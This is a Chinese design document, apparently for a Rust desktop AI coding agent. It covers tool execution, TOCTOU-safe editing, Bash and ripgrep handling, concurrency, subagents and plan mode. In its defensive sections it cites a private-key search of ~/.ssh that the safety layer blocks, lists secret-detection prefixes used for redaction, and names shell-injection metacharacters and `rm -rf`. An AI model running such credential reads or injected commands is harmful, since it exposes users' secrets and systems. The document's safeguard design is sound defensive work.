`[约束]` `Tool::call` 的返回类型是 `ToolOutcome`,**不是 `Result<_, _>`**。工具内部可以自由用 `?`,但必须在函数边界把 `Result` 转成 `ToolOutcome::Failed`:

```rust
async fn call(&self, input: Value, ctx: ToolContext) -> ToolOutcome {
    match self.run(input, ctx).await {
        Ok(out) => ToolOutcome::Ok { .. },
        Err(e) => ToolOutcome::Failed { error_for_model: e.to_model_string(), ui_payload: None },
    }
}
```

这样类型系统就保证了"工具错误不会抛穿主循环"。

### 6.3 双通道结果

同一个工具结果走两条完全独立的路径:

| 通道   | 方法                            | 例(Read 工具)                                 |
| ------ | ------------------------------- | --------------------------------------------- |
| 给模型 | `ToolOutcome::Ok.model_content` | 带行号的文件内容 + system-reminder            |
| 给 UI  | `ToolOutcome::Ok.ui_payload`    | `{ kind: "file_read", path, line_count: 42 }` |

`[约束]` **UI payload 是结构化数据,不是渲染好的字符串。**渲染在 React 侧做。

这是相对 TS 版本的一个实质改进:Claude Code 的 `renderToolResultMessage()` 直接返回 Ink 组件,内核和 UI 耦合在一起。桌面端不能这么做——内核要能在没有 UI 的情况下跑(测试、headless)。

```rust
#[derive(Serialize, Deserialize, JsonSchema)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum UiPayload {
    FileRead { path: PathBuf, line_count: usize, truncated: bool },
    FileDiff { path: PathBuf, hunks: Vec<DiffHunk> },
    BashOutput { stdout: String, stderr: String, exit_code: i32 },
    SearchResults { matches: Vec<SearchMatch>, total: usize },
    Todos { items: Vec<TodoItem> },
    Plain { text: String },
}
```

### 6.4 执行管线

```
 1. 工具查找(找不到 → alias 回退 → 仍无则 Failed 结果告知模型)
 2. 取消检查(已取消 → Cancelled)
 3. Schema 校验(serde + jsonschema)
    失败 → 把校验错误转成自然语言纠错指令
 4. validate_input() 语义校验(文件存在?已经 Read 过?)
 5. PreToolUse hooks
 6. 权限决策
    deny/ask 被拒 → Failed 结果
 7. call() 执行,progress 事件实时上抛
 8. 结果体积检查 → 超限落盘 + 预览替换
 9. PostToolUse hooks
10. panic 兜底:JoinError::Panic → Failed 结果
```

`[约束]` 第 10 步必须实现。工具在 `tokio::task` 里执行,panic 要被 `JoinHandle` 捕获转成 `Failed`,不允许 panic 逃逸到会话之外。

### 6.5 校验错误的措辞

错误文本是**给模型的纠错指令**,不是给人看的堆栈:

```xml
<tool_use_error>InputValidationError: Bash failed due to the following issue:
The required parameter `command` is missing</tool_use_error>
```

`[约束]` 不要把 serde 的原始错误(`missing field \`command\` at line 1 column 42`)直接喂给模型。要转成祈使句。Claude Code 源码里的原话:_"surprisingly, the model is not great at generating valid input"_——这一层翻译的投入回报很高。

### 6.6 先读后写协议

```rust
pub struct FileState {
    pub content: String,
    pub mtime: SystemTime,
    pub view: FileView,   // Full | Partial { offset, limit }
}
```

Edit 工具的 `validate_input` 检查链:

1. 自己从磁盘载入全文（缓存没有、只看过一段、或磁盘更新了都重新读）。不把"请先完整 Read"踢回给模型 —— Read 单次最多 2000 行，超长文件永远 Partial，那是死锁;
2. 按**磁盘全文**做 `old_string` 唯一性检查;
3. `call()` 内再做一次原子区段比对(防 TOCTOU);
4. 写入成功后回写缓存。

Write 仍要求先 Read：全量覆盖会盖掉没看到的内容。`Partial` 视图不拒绝 Write。磁盘 mtime 变了则拒绝，要求重新 Read。

`[约束]` 第 3 步不能省。第 2 步的检查和实际写入之间有时间窗口,外部编辑器可能正好在这个窗口里保存。

`[约束]` 第 3 步的比对必须比对**内容**,不能只重查 mtime。HFS+ 和部分 NFS 上 mtime 精度只有 1 秒,用户在同一秒内保存的话 mtime 完全可能不变。只查 mtime 等于没查,而失败模式是静默覆盖用户的改动。

`[约束]` `validate_input` 和 `call()` 里的检查都要有,不是冗余。执行管线是 `validate_input → 权限决策(可能弹窗等用户)→ call`,弹窗那段时间没有上界。前者给模型早反馈省一轮往返,后者是唯一真正拦得住 TOCTOU 的地方。写测试时要有绕过 `validate_input` 直接调 `call` 的用例,否则删掉 `call` 里的检查不会有任何测试失败(§VERIFICATION 5.5 就是这么发现的)。

**Delete 是第三个会记基线的文件工具。** 它存在不是因为模型删不了文件(Bash 的 `rm` 一直可以),而是两件 `rm` 给不了的事:弹窗里摆出要删的正文让用户确认,以及进检查点(字面路径的 `rm` 现在也被 §8.6 的 Bash 比对记上基线,但那条路弹窗里只有一行命令)。Delete 在删之前把正文原样读下来 `note_baseline`,之后走的就是 Write 新建文件那条路的镜像。

- 只删**单个文本文件**。目录、二进制一律拒绝并指回 Bash,同时明说那条路不进回退:基线是 `Option<String>`,二进制塞不进去,塞 lossy 文本进去回退写回的就是坏文件;目录递归删掉的东西一层都记不下来。
- 基线记**磁盘原样**(含 BOM、保留 CRLF),不是解码归一化后的文本。回退时 v0 会被原样写回,归一化过的写回去等于把 CRLF 文件改成了 LF。
- 不要求先 Read。删除是整文件粒度,用户在弹窗里看到的路径 + 正文前若干行就是要批的全部;`AskPreview::FileDelete` 要带正文,所以权限闸持有一份 `FileSystem` 去读盘 —— 只给路径等于让用户盲签一次删除。
- 权限上和改文件一个待遇:「每次询问」下问(弹窗里有正文),「自动」「全部放行」下直接做 —— 进了检查点,删掉的能恢复。早先「编辑放行」那一档单独不放行删除,那一档已经没有了(§9.1.1)。
- `FileSystem::remove_file` 只删文件,目录报错不递归。`Delete` 是 `is_destructive`。

### 6.6.1 编码与换行:保不住就拒绝

读-改-写链路上,工具收到的是字符串,写回去的是字节。这中间任何一次有损转换都会永久毁掉用户的文件,而且**不报任何错**。

`[约束]` 解码用 `str::from_utf8`,不用 `from_utf8_lossy`。lossy 把无效字节替换成 U+FFFD,读出来看着正常,一旦被 Edit 全量写回,原始字节就没了。宁可拒绝读,也不能悄悄改。

`[约束]` 含 NUL 字节的文件按二进制拒绝。它基本不可能是文本,而按文本处理的话截断行为依赖具体实现。

`[约束]` 换行风格和 BOM 要原样还原。把 CRLF 文件写成 LF,表现是改一行导致整个文件进 diff —— 真正的改动被淹没在几百行噪音里,review 的人看不见。

`[约束]` 混合换行(同一文件里既有 LF 又有 CRLF)不做归一化,原样保留。归一化是"顺手修一下"的诱惑,但它把一次编辑变成了一次全文件重写。

### 6.6.2 Edit 的唯一性要求

`old_string` 在文件里必须恰好出现一次,否则拒绝;要改多处得显式传 `replace_all`。

`[约束]` 匹配到多处时不能"改第一处"。模型以为改的是这一处,实际改了另一处,代码悄悄坏掉且全程无错误 —— 这是最难查的一类 bug。

匹配失败时的错误消息要区分原因。"没找到"对模型没有任何指引,它会原样重试:

| 情况                    | 给模型的话                                    |
| ----------------------- | --------------------------------------------- |
| `old_string` 带行号前缀 | 指出 Read 的行号是显示用的,不是文件内容       |
| trim 后能匹配上         | 指出是缩进或行尾空白对不上                    |
| 只有换行风格不同        | 指出文件用的是 CRLF                           |
| 匹配到多处              | 给出出现次数,建议扩大上下文或用 `replace_all` |

`[约束]` 拒绝的**理由**要精确,不能只表达"拒绝了"。"文件被改了"和"你还没读过"对模型是两条完全不同的指令 —— 前者让它重读确认,后者让它先读。给错了它会空转一轮。

### 6.7 结果体积的多层防线

| 层         | 机制                                                                    | 参数                      |
| ---------- | ----------------------------------------------------------------------- | ------------------------- |
| 工具自限   | Read 超行数/字节上限截断并说明怎么翻页;Bash / Grep 截断输出            | 2000 行 / 256KiB;30k 字符 |
| 单结果落盘 | 超阈值的文本结果写进工件目录,模型收到路径 + 头尾各 2KiB 预览(`Spilled`) | 64KiB                     |
| 单消息聚合 | 并行 N 个工具结果合计超限 → 替换。**未实现**,见 §10.3                    | —                         |
| 历史清理   | 旧轮次结果清成占位符                                                    | 见 §10.3                  |

`[约束]` Read 豁免落盘(`scheduler.rs` 的 `SPILL_EXEMPT`)。否则会产生"Read → 结果落盘成文件 → 模型又去 Read 那个文件"的循环。`Tool::result_budget` / `ResultBudget` 是早期按工具配预算的设计,调度器现在不读它,落盘阈值是统一的。

`[约束]` 空结果必须替换成占位文本。部分模型见到空 tool_result 会误判任务结束。现在只有 OpenAI 兼容这一路做了(`openai/text.rs` 换成 `(completed with no output)`)。

### 6.7.1 出口凭证遮蔽

工具结果发给模型前,高置信度的密钥特征(PEM 私钥块、AKIA/ASIA、gh*_、sk- 长 key、Stripe/Slack/Google 前缀)被换成 `[已遮蔽:<种类>]` 占位符,末尾附一句给模型的说明(不说明它会换个工具重试)。实现在 `riot-tools/src/redact.rs`。

`[约束]` 收口在调度器的 `split_outcome`(Ok / Failed 的文本都过),不散到各工具 —— 新接的工具(含 MCP)自动被覆盖,忘不掉。

三条刻意的边界:

- 只遮**模型自主读到的**。用户 `@` 引用、粘贴进输入框的内容不动 —— 那是他明确的选择;
- 只认**厂商前缀的高置信度特征**,不做熵检测/JWT —— 开发场景遍地长随机串,误报几次这层就会被要求加开关,而窄而准的层不需要开关;
- UiPayload 不经过遮蔽,界面照常显示原文 —— 对用户遮他自己的文件毫无意义。

这层是 §9.2.3 凭证**路径**检查的内容侧兜底:改名成 `notes.txt` 的私钥、被 `cat` 进日志的 token、网页里泄漏的 key,路径检查都看不见。

### 6.8 子进程类工具

#### 6.8.1 Bash:一次性执行,不是持久 shell

每次调用起一个新的 `bash -c`,`cd` 不跨调用生效。

代价是模型会写出 `cd foo` 然后下一条命令找不到文件,所以 prompt 里必须**明确写出这一点**。换来的是:没有跨调用的隐藏状态。持久 shell 的环境变量、`set -e`、后台任务、被 `cd` 到某个已删除目录——这些状态对模型不可见,却会让同一条命令在不同时刻有不同结果,而模型没有任何办法观测或复位。

`[约束]` 用 `bash -c`,**不要加 `-l` 或 `-i`**。登录/交互 shell 会读用户的 rc 文件,那里的 alias 和 shell 函数会让同一条命令在不同机器上做不同的事,而模型看不到那些配置。"让 alias 生效"听起来是便利,实际是把不可观测的状态引进了执行环境。

`[约束]` Windows 上**不能把 `bash` 交给 PATH 解析**。只要启用过 WSL 功能,`C:\Windows\System32\bash.exe` 就在 PATH 里而且排得很前——那是 WSL 的启动器,不是 bash。它会进到 Linux 那侧的文件系统里执行,工作目录 `D:\…` 在那边并不存在,报出来的是 `execvpe(/bin/bash) failed: No such file or directory`:看着像"没装 bash",实际是"找错了 bash",于是 Bash 工具在 Windows 上整个不可用。

查找顺序:`RIOT_BASH`(逃生舱)→ 顺着 PATH 里的 `git.exe` 反推 Git for Windows 的 `<root>\bin\bash.exe` → 常见安装位置 → PATH 里其它 bash(**跳过 System32**)。反推 git 比猜安装目录准——用户可能装在别的盘;而装了 git 就有 bash,这个应用本来就依赖 git。

`[约束]` 必须注入非交互环境变量。agent 执行 shell 最常见的挂死原因是交互式命令:`git commit`(无 `-m`)开编辑器,`git log` 开分页器,两者都在等一个永远不会来的按键。

| 变量                               | 值      | 挡住什么                                                          |
| ---------------------------------- | ------- | ----------------------------------------------------------------- |
| `GIT_EDITOR` / `EDITOR` / `VISUAL` | `true`  | 编辑器等待保存退出                                                |
| `GIT_PAGER` / `PAGER`              | `cat`   | 分页器等待翻页按键                                                |
| `NO_COLOR`                         | `1`     | ANSI 转义序列(对模型是纯噪音,还占 token)                          |
| `GIT_TERMINAL_PROMPT`              | `0`     | git 去开 `/dev/tty` 要用户名（无 TTY 时报 Device not configured） |
| `SSH_ASKPASS_REQUIRE`              | `force` | OpenSSH 在无 TTY 时改走 `SSH_ASKPASS`，而不是挂死                 |

`GIT_ASKPASS` / `SSH_ASKPASS` 由宿主在启动时注入（`gui_env` 吸入登录 shell 的 `SSH_AUTH_SOCK` 等变量，`askpass` 再挂上助手）。助手把提问转到宿主弹窗，和 VS Code Git 扩展同一条路。Bash 工具本身不覆盖这两项 —— 没装助手时 git 立刻失败，不假装能提问。

超时能兜底,但那意味着用户白等两分钟换一个没有信息量的失败。

不注入 `CI=1`。它确实能关掉更多交互,但也会改变被执行命令本身的语义(测试框架在 CI 下行为不同),那超出了"防止挂住"的范围。

`[约束]` 输出截断保留**头和尾**,不能只保开头。命令输出里最有价值的部分通常在末尾:编译器的 `error: aborting due to 3 previous errors`、测试框架的失败汇总、脚本的最后一条日志。只保头部的话模型看到的是一堆编译进度,而真正的错误原因被丢了。

`[约束]` 超时后已产出的输出照样给模型。只说"超时了"等于让它从零开始猜,而超时前的输出往往正好指出卡在哪一步。

`[约束]` 非零退出的措辞要中性。`grep` 没匹配返回 1、`diff` 有差异返回 1,都是正常结果。说成"命令执行失败"会诱导模型去修一个根本没坏的东西。给出退出码和完整输出,让它自己判断。

`[约束]` `is_read_only` 与权限层用同一套判定(`bash::is_read_only`)。两处用不同标准的话,会出现"权限层要求确认、调度器却让它并发跑"这种自相矛盾的状态。解析不出结构时返回 `false`——fail-closed。

#### 6.8.2 Grep:参数走 argv,不拼 shell

底层是 ripgrep。参数通过 `ProcessSpec { program, args }` 传给子进程,**不经过 shell**。

这不是实现细节。它意味着模型给的 pattern 里就算有 `$(...)`、`` ` ``、`;` 也只是普通字符。改成拼 shell 命令的话,每一个搜索词都得先转义一遍,而漏掉一处就是命令注入——搜索词恰恰是最容易包含元字符的输入。

`[约束]` pattern 用 `-e` 传,不做位置参数。以 `-` 开头的搜索词(搜 `--force`)会被 rg 当成 flag 解析,结果不是报错就是激活一个碰巧存在的开关。路径前加 `--` 同理。

`[约束]` 加 `--no-config`。用户的 `RIPGREP_CONFIG_PATH` 里可能有 `--smart-case`、`--hidden`,那会让同一次搜索在不同机器上给出不同结果,而模型和我们都看不到那份配置。

`[约束]` 区分 rg 的退出码 1(无匹配)和 2(出错)。合并的话"没搜到"会被报成搜索失败,模型会去调参数重试——而正确的下一步是换个搜索词或者接受这个结果。无匹配时顺带提醒 gitignore,那是"文件明明在那儿却搜不到"的最常见原因。

搜索根不受项目目录限制（见 §9.5.1）。敏感目标由安全检查那层管——`Grep -l "BEGIN PRIVATE KEY" ~/.ssh` 拦在 §9.4，不在这里。

正则在本地先编译一次再发给 rg。让 rg 去报错的话,模型收到的是一段 regex 内部诊断,而且白等一次进程启动。

---

## 7. 工具调度与并发

### 7.1 并发判定是函数,不是标签

```rust
// 只读工具
impl Tool for ReadTool {
    fn is_concurrency_safe(&self, _: &Value) -> bool { true }
}

// Bash:按命令内容动态判定
impl Tool for BashTool {
    fn is_concurrency_safe(&self, input: &Value) -> bool { self.is_read_only(input) }
    fn is_read_only(&self, input: &Value) -> bool {
        // 命令名 + 显式安全 flag 白名单,见 §9.4
        analyze_command(input).map(|a| a.is_read_only).unwrap_or(false)
    }
}
```

同一个 Bash 工具,`ls -la` 可以和 Read 并行,`rm -rf` 必须独占串行。

### 7.2 分批调度

```
[read A, read B, edit C, read D, read E]
  → 并行批 [read A, read B]
  → 串行批 [edit C]
  → 并行批 [read D, read E]
```

- **连续的**并发安全工具合并成一批并行执行,上限 10;
- 非安全工具单独成批,严格串行;
- schema 解析失败、工具未注册、`is_concurrency_safe` panic → 一律按不安全处理。

`[约束]` fail-closed 的方向在这里很明确:判断不了就串行。代价是慢一点,而反过来(判断不了就并行)的代价是并发写同一个文件。`is_concurrency_safe` 要用 `catch_unwind` 包住——工具是第三方可扩展的(MCP),一个 panic 不该拖垮整批。

`[约束]` 并发上限传 0 时必须夹到 1(退化成全串行),否则并行批永远装不满,循环逻辑会退化。

`[约束]` 分批必须保持模型给出的原始顺序。不允许为了提高并行度而重排(比如把后面的 read 提到 edit 前面)——模型的工具顺序常常隐含依赖。

### 7.3 结果保序输出

并行执行,但**结果按入队顺序 yield**。进度事件可以插队立即 yield。

```rust
// 用 FuturesOrdered 而不是 FuturesUnordered
let mut batch = FuturesOrdered::new();
for tool_use in concurrent_group {
    batch.push_back(execute_one(tool_use, ctx.clone(), cancel.child_token()));
}
while let Some(outcome) = batch.next().await {
    yield AgentEvent::Message(tool_result_message(outcome));
}
```

`[约束]` 用 `FuturesOrdered`。transcript 的消息顺序必须可重放,`FuturesUnordered` 会让顺序依赖调度时序,黄金回放测试就废了。

### 7.4 兄弟错误级联

Bash 工具失败 → 取消同批次所有兄弟。Read / Grep 等失败 → **不**级联。

理由:bash 命令常有隐式依赖(`mkdir foo` 失败后 `cd foo && ...` 无意义),而只读工具彼此独立。

判定走 `Tool::cascades_on_failure()`,默认 `false`。

`[约束]` 这个默认值的方向和其它 fail-closed 默认值**相反**,是刻意的。这里"安全"指的不是少做事:级联会误杀无关工具,用户看到一串"已取消"却不知道为什么;而不级联最多是多跑几个注定失败的命令,那些失败本身是可见的。**误杀比浪费更难排查。**

一开始想用 `interrupt_behavior() == Cancel && !is_read_only(input)` 推导,不行:并行批里全是 `is_concurrency_safe` 的工具,而 Bash 的只读命令(`ls`、`cat`)恰好都满足 `is_read_only`。按那个公式推,并行批里永远不会级联——可是几个并行的 `ls` 之间照样有隐式依赖。级联是**工具语义**,不是输入属性,得单独一个方法。

`[约束]` **级联必须在工具启动前生效,不能是"跑完再丢弃结果"。**后者的副作用照样发生了,只是模型看不到——那比不级联更糟。实现上表现为:`run_one` 在构造 `ToolContext` 之前先查 `cancel.is_cancelled()`。

`[约束]` **被取消的工具不触发级联。**`ToolOutcome::Cancelled` 不算失败。否则一次用户中断会在批次内引发连锁取消,而用户只按了一次停止。

### 7.4.1 兜底:每个 tool_use 恰好一个 tool_result

`[约束]` 这是整个系统里最脆弱的不变量。断了之后下一次 API 请求直接 400,而错误信息不会告诉你是哪个 id 缺了。

调度器里有五条路径能让它断掉,每条都要显式补结果:

| 路径       | 处理                                          |
| ---------- | --------------------------------------------- |
| 工具未注册 | 返回带可用工具列表的错误结果,让模型能改       |
| 工具 panic | `catch_unwind` 兜住,转成失败结果              |
| 级联跳过   | 补一条"同批次其它工具失败,已跳过"             |
| 用户中断   | 剩余批次**继续遍历**补结果,不能 `break`       |
| 取消       | `ToolOutcome::Cancelled` 也要转成 tool_result |

第四条特别容易写错:中断后直觉是跳出循环,但那样后面批次的 `tool_use` 就全成了孤儿。

### 7.5 流式工具执行(阶段 C,先不做)

LLM 还在输出后续内容时,先到达的 `tool_use` 已经开始执行。收益明显但复杂度高(乱序缓冲、级联取消、降级时的孤儿结果清理)。

`[约束]` 第一版**不实现**。

`[现状]` 原设计要求执行入口接 `Stream<Item = ToolUse>`,好让以后接流式不改调用方。实际入口是 `ToolRunner::run_batch(Vec<ToolCall>, …) -> BatchStream`(`riot-protocol/src/runner.rs`):输入是一整批,输出才是流。要做流式执行时这个签名得改。

### 7.6 子 agent:同步、后台、续接、分叉 ⭐

Task 工具就是**再跑一遍主循环**(`riot_kernel::subagent`):独立 system、独立工具集、独立上下文,跑完把最后一条 assistant 文本交回。它的每个工具调用走和父完全相同的调度器和权限闸。在这个基础上有四种跑法,差别只在"谁等它、结果交给谁":

| 跑法 | 触发                      | 结果去处                                                         |
| ---- | ------------------------- | ---------------------------------------------------------------- |
| 同步 | 默认                      | 作为这次 Task 调用的 tool_result 回给父                          |
| 后台 | `run_in_background: true` | 立刻返回 agent id;跑完合成一条**完成通知**交给父会话             |
| 续接 | `resume: <agent id>`      | 带着那个子 agent 的全部历史再跑一段,同步或后台                   |
| 分叉 | `resume: "self"`          | 把父复制成后台子 agent:同 system、同工具清单、到此为止的全部历史 |

**完成通知**(`riot_kernel::tasks::notice_message`)是一条 user 消息:正文在 `SystemReminder` 附件里给模型读,`MessageMeta::task_notice` 给界面画成卡片、给轮边界判定(`Message::is_user_prompt` 视它为一轮的起点)。投递(`Session::deliver_task_notice`)在 `running` 锁下三选一:父在跑 → 进插话队列,内核在安全点注入(队列条目 `input: None`,排队面板看不见、删不到);父空闲 → **用上一轮的配置唤起新的一轮**(`LastTurn`,见下);会话在关 → 丢弃。这就是 Cursor "委派完结束回合、完成即通知"的后半段 —— 父 agent 不 await、不轮询。

`[约束]` 唤醒轮沿用**上一轮**的模型端点、能力、上限(`LastTurn`),不问宿主。这是"宿主每轮现给配置"的唯一例外:那一轮不是宿主发起的,没人现装。会话自己的活设置(模式、venv、追加提示词、思考策略)照常从会话上现读 —— 用户在界面上把模式切成规划,唤醒轮也按规划跑。

`[约束]` 没赶上安全点的通知(轮被中断 / 出错 / 跑满步数)攒进 `pending_notices`,**下一轮开工时注入**,不在收尾处立刻唤起新的一轮 —— 用户刚按了停止,多半是要改说法,这时候冒出一轮"收到通知"是在和他抢话;出错的再唤一轮多半原样再错。**模型正常说完的轮次是例外**(`Session::settle_turn`,判据 `leftover_notices_wake`):通知只是到得早了几毫秒(主循环最后一次 drain 之后、`running` 释放之前),排进了一个再没人取的队列,收尾处就地接管 `running` 唤起新的一轮 —— 和 `deliver_task_notice` 撞上空闲会话做的是同一件事。攒到下一轮的话,多任务模式下主 agent 本来就闲着等通知,"下一轮"要等用户开口,用户看到的是子 agent 早已跑完、主 agent 却一直不接手。重新生成不夹带通知:那一轮的历史已经截到提问,塞进去会改变被重来的问题。

`[约束]` 用户按停止只停前台;后台子 agent 有自己的令牌和面板上的停止键。关会话 / 退应用(`abort_turn`)才连后台一起停,此后到达的通知丢弃(`closing`)。

**递归靠深度计数器,两层到顶**。主 agent 的 Task 是深度 0;它派的 `general-purpose` 子 agent 和分叉拿到深度 1 的 Task —— **同名、同 schema、同描述**,只是运行时不同:能开同步子 agent,拒绝 `resume: "self"`,后台请求降成同步(通知投递到会话的队列,而子 agent 不是会话)。深度 1 派出去的清单里没有 Task,结构上封死;`explore` 任何时候都没有(只读再拆一层没意义,便宜档账单翻倍)。给子 agent Task 的理由是 Cursor 同款:worker 自己判断"这活可以拆两条线"比主 agent 预先想好拆法更准。分叉必须带 Task 还因为工具清单是请求形状的一部分,少一个前缀缓存就全失(~100k 的上下文重算一遍)。子 agent 派的子 agent 登记 `parent`,`task.history` 连后代一起回,界面把它们缩进挂在父那行下面(树形)。

`[约束]` `TaskTool::prompt` 和 schema 不得随 `depth` 变。变了分叉的第一次请求就不命中缓存,这条约束由分叉的存在理由撑着。

**分叉种子**(`ForkSeed`)在 run_inner 装配完就存在会话上:system、工具清单(Task 已换成 depth 1 那份)、prompt 上下文、延迟池、权限闸、provider、模型、上限、思考策略。不存 `Arc<Registry>` —— 父的注册表里有 depth 0 的 Task,它的 deps 能摸到会话(`Weak`),存注册表回来就是引用环。分叉的历史取**此刻**的活历史,末尾悬空的 tool_use 由 `fork_prelude` 补齐(把它分叉出来的那次调用标"这就是你",兄弟调用标"结果在父那边")。调度器走父的 `build_scheduler`:同一个文件状态缓存(分叉继承了父读过什么,改动追踪也记同一本账)、同一个沙箱、同一个闸。

`[取舍]` 分叉和父共享浏览器、终端面板。它们是会话级独占资源,同时操作会打架;但分叉的本意是接管实质工作、父退到协调,给分叉 `NoBrowser` 会让它面对一段"刚才浏览器里看到……"的历史却没有浏览器,更糟。真正并发驾驭的情形靠 Task 的提示词约束。

**登记表**(`riot_kernel::tasks::BackgroundTasks`)记会话里跑过的每个子 agent —— 同步的也记,续接要它的历史。历史留在内存,**边跑边追加**;只保留最近 24 个已结束的在内存里,更早的要看、要续接时从它的 transcript 读回来。每个子 agent 的状态变化都推 `AgentEvent::BackgroundTask`(全量视图,不进 transcript;切回会话靠 `session.resume` 快照):后台任务面板只画 `background == true` 的,Task 工具卡片按 `tool_use_id` 认领自己的那个,直播"标题 · 模型 · 正在做什么"(照 Cursor 的子 agent 行)。

**登记表跨越重启**(照 Cursor:重启之后子 agent 的会话照样能点开)。视图(标题、类型、模型、哪次 Task 开的、父子关系、状态、用量)在每次登记 / 收场时整份写进 `sessions/subagents/<会话>/tasks.json`(`riot_store::TaskIndex`,先写临时文件再改名,写盘在后台任务里),会话水合时读回来(`Session::restore_tasks` → `BackgroundTasks::restore`),随 `session.resume` 快照回给界面;上个进程里还在跑的标成已取消 + "已中断"。消息不进快照:每个子 agent 的 transcript 本来就在同目录的 `<agent>.jsonl`,恢复回来的登记项内存里没有历史,`task.history` / 续接发现历史不在内存就读盘。老会话(早于快照)没有 `tasks.json`:水合时扫子 agent 目录,从对话历史里的 Task 调用(tool_use 给标题 / 类型 / 是否后台,tool_result 正文里带 agent id,完成通知给状态)把视图推回来(`tasks::reconstruct_views`),推完当场落盘 —— 和改动基线的 sidecar 同一个路子。

`[约束]` 分叉出来的子 agent 重启后**能看不能续**:它继承的父历史没写进自己的 transcript(那是父会话的对话),盘上那截接不回一份完整的请求历史,`resume` 会得到一句"重新发起一个新任务"。

**子 agent 的会话可看**(照 Cursor:点子 agent 开一个只读标签)。`task.history` 回它到此刻为止的消息,右侧抽屉的 `subagent` 标签轮询它(1.2s,跑完即停)—— 子 agent 的消息**不走主事件流**:几个并行的侦察每秒几十条工具结果,全推给前端只为一个可能没开的面板不值。分叉只回它自己产生的那段(`view_from`),继承的父历史是父会话的对话,用户正对着它。入口三处:Task 卡片、后台任务面板、回答里的 `[标题](agent:<id>)` 链接(Task 的提示词和结果脚注都教模型这么写)。没有输入框:子 agent 的对话对象是主 agent,追加指令是主 agent 的事(`resume`)。

`[约束]` 子 agent 的成本档(便宜模型、轮数上限)属于**类型**,续接沿用原类型 —— `resume` 时传 `subagent_type` 不能把一个 explore 升级成会写。

**多任务模式**(Cursor Multitask 的复现,`TurnConfig::multitask`)是上面这些原语之上的一层**纪律**,不是新能力:开着时主 agent 被要求把一切非琐碎的实质工作交给后台子 agent、委派完就结束回合、前台只做协调;零到一次工具调用能答完的直接答;不要为了并行而拆碎。准则文本在 `prompt::multitask_reminder`,走和规划模式提醒同一条**消息侧注入**的路(进出模式不能让前缀缓存作废):进入后第一轮完整版(~500 token),之后每轮一句短提醒,历史被动过(压缩 / 回退 / 撤回)重注完整版;关掉那一轮说一次"恢复正常"。唤醒轮也注 —— 被通知叫醒后要接着协调,不是顺手自己干起来。

界面上三个入口,对应 Cursor 的三个 SimulatedMsgReason:开关放在 composer 的「工作方式」菜单里(Agent / Plan / 多任务三选一,pill 带 ⑂;权限档不在这个菜单里,在顶栏会话标题旁的下拉里切);「转到后台」只在跑轮时出现、挨着停止键(`Nudge::StartMultitasking`:让模型 `resume="self"` 分叉手头的活然后停下);「构建」/「并行构建」在计划写好之后顶替发送键出现(`Nudge::BuildPlan` / `Nudge::BuildInParallel`,见下面的规划模式一节)。「转到后台」是 `turn.nudge`:一条 `QueuedKind::Nudge` 的队列条目(面板看不见),内核在下一个安全点注入 —— 按钮是对正在进行的工作说话,没有轮在跑就落空。两个构建键相反,它们出现时回合已经结束,提醒随新开那一轮的用户消息一起进历史(`TurnInput::nudge`,附在正文之后)。

`[约束]` **轮中按钮的注入时机是「下一批工具结果就位」,不是「整轮跑完」**,走 `InputQueue::drain_out_of_band`(和用户插话的收尾 `drain` 是两个取用点,见 §5)。这一点错了功能就等于没有:实测过的表现是用户点了「转到后台」毫无反应,模型把手头的活从头做到尾、写完总结,收尾 drain 才读到提醒,然后开一轮去分叉一个做已经做完的活的子 agent。后台子 agent 的完成通知同路 —— 它也是对手头这件事说话。

`[约束]` 轮次半路收场时(用户按停止、出错)队列残留三种处置,见 `run_locked` 的收尾:插话交前端面板、通知攒进 `pending_notices`、**按钮提醒作废**。提醒留到下一轮的话,用户下次随便问句什么都会被无端分叉到后台。

`[约束]` 「并行构建」= 进入多任务模式,宿主在 `send_turn` 收到 `BuildInParallel` 时顺手把会话的 multitask 记成 true —— 内核那边随 TurnConfig 现设,宿主不记的话下一轮又把 false 传回去。

### 7.7 规划模式:计划文件、构建键、模式建议 ⭐

规划模式是 Cursor Plan mode 的复现,三件东西拼成闭环(计划文件、构建键、模式建议)。

`[约束]` **规划和权限档是两个维度,各存各的。** 权限档(`PermissionMode`:每次询问 / 自动 / 全部放行,见 §9.1.1)管"动手之前问不问";规划(`planning: bool`)管"这段时间能不能动手"。会话(`Session::mode` / `Session::planning`)、闸(`mode_live` / `planning_live`)、宿主的会话记录(`mode` / `planning`)、`TurnConfig`、`PermissionContext` 里都是两个字段,进出规划不碰权限档。`PermissionMode::Plan` 只剩三个用处:认旧数据(入口处 `PermissionMode::split()` 拆成"最严那一档 + 规划中")、当理由标签(`DecisionReason::Mode { mode: Plan }` = "是规划拦的")、给提示词那一侧当"这一轮按什么方式干"的合并视图(`Session::work_mode`)。

早先规划就是 `PermissionMode` 的一个取值,进规划等于把权限档**换掉**:用户选了放行(现在的「自动」),模型建议进规划、用户点了「切换」,从此侦察阶段每条 `python3 - <<EOF` 都要问,而顶栏还写着放行(界面记得进规划前那一档,宿主和内核不知道)。两个互不相干的问题挤在一个字段里,答了一个就丢了另一个。

**计划是一份文件。** 模型在规划模式下只读侦察,想清楚之后调用 `CreatePlan`(`riot_tools::tools::plan`),把计划写成 `<项目>/.riot/plans/<标题 slug>-<调用 id 尾巴>.plan.md`。它**不阻塞、不弹窗**:文件写下就返回,模型收一句"计划已保存,用一两句话收尾",回合结束。前端认出这次调用(对话流里一张计划卡,`ProcessFold` 不折它),在右侧抽屉开一枚「计划」标签(`PlanPanel`)渲染这份文件:撰写中边流边渲染 `tool_input` 里的 `plan` 字段(`streamingPlan`),落定后读磁盘上的文件,模型每 Edit 一次(`editCount`)、每跑完一轮重读一次。旧版(对照 Claude Code 的 ExitPlanMode)把计划塞在工具参数里、用权限弹窗的批准当出口 —— 用户说"端口改成 8200",模型得把三页纸重交一遍;文件版改计划就是一次 Edit。

`[约束]` `CreatePlan` 给模型的结果**第一行**固定是 `Plan file: <相对路径>`(`PLAN_FILE_LINE_PREFIX`),前端靠这一行知道文件在哪(`src/lib/plan.ts`)。工具的 `ui_payload` 到不了前端,路径又是内核现编的,两边只能约定一个可解析的行。

